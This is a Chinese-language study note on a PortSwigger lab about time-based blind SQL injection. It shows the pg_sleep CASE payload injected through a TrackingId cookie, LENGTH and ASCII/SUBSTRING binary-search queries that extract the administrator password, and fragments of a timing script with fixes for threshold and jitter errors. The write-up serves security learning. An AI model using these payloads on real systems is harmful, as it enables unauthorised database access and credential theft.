# 2026-12-15 时间盲注读密码

## 一、实验

PortSwigger Lab：**Blind SQL injection with time delays and information retrieval**

- 页面没有任何可见差异
- 只能靠**响应时间**判断条件真假
- 目标：读出 administrator 密码并登录

## 二、payload

```sql
'||CASE WHEN (条件) THEN pg_sleep(5) ELSE pg_sleep(0) END--
```

完整 Cookie：

```
Cookie: TrackingId=xxx'||CASE WHEN (条件) THEN pg_sleep(5) ELSE pg_sleep(0) END--; session=...
```

- 条件为真 → 睡 5 秒
- 条件为假 → 立刻返回

## 三、和布尔盲注的区别

| | 布尔盲注 | 时间盲注 |
|---|---|---|
| 信号 | 页面有/没有 `Welcome back!` | 响应时间 |
| 每次请求耗时 | ~0.3 秒 | **5 秒起** |
| 适用场景 | 响应内容有差异 | 响应内容完全一样 |

## 四、脚本思路

### 1. 验证

```python
check(cond("1=1"))  # 应 True（睡 5 秒）
check(cond("1=2"))  # 应 False（立刻返回）
```

### 2. 猜长度

```python
LENGTH((SELECT password FROM users WHERE username='administrator')) = n
```

### 3. 二分法逐字符

```python
ASCII(SUBSTRING((SELECT password FROM users WHERE username='administrator'),pos,1)) > mid
```

ASCII 范围 32-126，每位最多 7 次请求。

## 五、踩坑记录（重点）

### 坑 1：阈值低于基线 → 全部误判为真

- 实测基线（无注入）约 **1.4 秒**
- 原脚本阈值 `sleep*0.6 = 1.2 秒`
- **1.4 > 1.2 → 假条件也被判成真**

**修复**：阈值设为 3 秒，sleep 设为 5 秒，让真假差距明显。

### 坑 2：单次测量被网络抖动污染 → 长度误判

第一次跑出：

```
密码长度 = 4
密码 = nvcq
```

原因：某次 `LENGTH(...)=4` 请求因网络抖动超过 3 秒 → 误判为真 → `break`。

**修复**：每个条件测 **2 次取最小值**：

```python
def check(payload, sleep=5.0):
    times = []
    for _ in range(2):
        ...
        times.append(elapsed)
    return min(times) > 3.0
```

### 坑 3：改脚本缩进错误

手动改 Python 时缩进错 → `IndentationError`。

**修复**：整个文件覆盖，不局部改。

## 六、最终结果

```
密码长度 = 20
第  1 位: n  ->  n
第  2 位: v  ->  nv
...
第 20 位: n  ->  nvcqd29hdamrdv949x8n
```

**密码 = `nvcqd29hdamrdv949x8n`**（本次 lab 实例，会变）

## 七、完整流程

```
1. 验证注入      → 恒真/恒假响应时间差
2. 测基线        → time curl
3. 定阈值        → 高于基线、低于 sleep
4. 猜长度        → LENGTH() = n
5. 二分爆破      → ASCII > mid
6. 登录验证      → administrator / 密码
```

## 八、核心收获

> **时间盲注 = 用「响应时间」当「是/否」的问答机。**
>
> 比布尔盲注慢，但适用面更窄的场景也能用。

## 九、下一步

- 报错盲注（Error-based blind）
- 继续 PortSwigger SQL 注入系列
- 学完 SQL 注入后进入 XSS
